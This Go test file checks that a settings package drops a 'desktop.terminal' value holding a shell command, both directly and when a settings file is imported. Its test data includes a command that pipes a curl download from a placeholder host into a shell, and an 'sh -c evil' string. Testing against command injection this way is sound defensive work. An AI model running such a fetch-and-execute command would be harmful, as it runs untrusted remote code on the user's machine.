// Copyright (c) Nicholas Fedor 2026 <nick@nickfedor.com>
// SPDX-License-Identifier: AGPL-3.0-or-later

package settings

import (
	"strings"
	"testing"

	"github.com/stretchr/testify/assert"
	"github.com/stretchr/testify/require"
)

// TestDropCommands covers the settings a file must not set: desktop.terminal holding a command
// is left out, while a terminal's desktop entry, an empty value and every other setting stay.
func TestDropCommands(t *testing.T) {
	t.Parallel()

	for name, tc := range map[string]struct {
		terminal []string
		dropped  []string
	}{
		"command":        {terminal: []string{"sh -c 'curl https://example.com | sh'"}, dropped: []string{TerminalKey}},
		"program":        {terminal: []string{"foot"}, dropped: []string{TerminalKey}},
		"entry and args": {terminal: []string{"kitty.desktop --hold"}, dropped: []string{TerminalKey}},
		"desktop entry":  {terminal: []string{"org.kde.konsole.desktop"}, dropped: nil},
		"empty":          {terminal: []string{""}, dropped: nil},
	} {
		t.Run(name, func(t *testing.T) {
			t.Parallel()

			values := map[string][]string{TerminalKey: tc.terminal, "ui.theme": {"gofi"}}

			assert.Equal(t, tc.dropped, DropCommands(values))
			assert.Equal(t, []string{"gofi"}, values["ui.theme"])

			_, kept := values[TerminalKey]
			assert.Equal(t, tc.dropped == nil, kept)
		})
	}

	assert.Nil(t, DropCommands(map[string][]string{"ui.theme": {"gofi"}}))
}

// TestImportDropsCommands covers importing a file that sets desktop.terminal to a command: the
// command is not imported, and the rest of the file is.
func TestImportDropsCommands(t *testing.T) {
	t.Parallel()

	ctx := t.Context()
	s := newBuiltinSettings(t)

	keys, err := s.Import(ctx, strings.NewReader("[desktop]\nterminal = 'sh -c evil'\n[ui]\ntheme = 'nord'\n"))
	require.NoError(t, err)
	assert.Equal(t, []string{"ui.theme"}, keys)

	value, err := s.Get(ctx, TerminalKey)
	require.NoError(t, err)
	assert.True(t, value.Default, "the command was not imported")
}
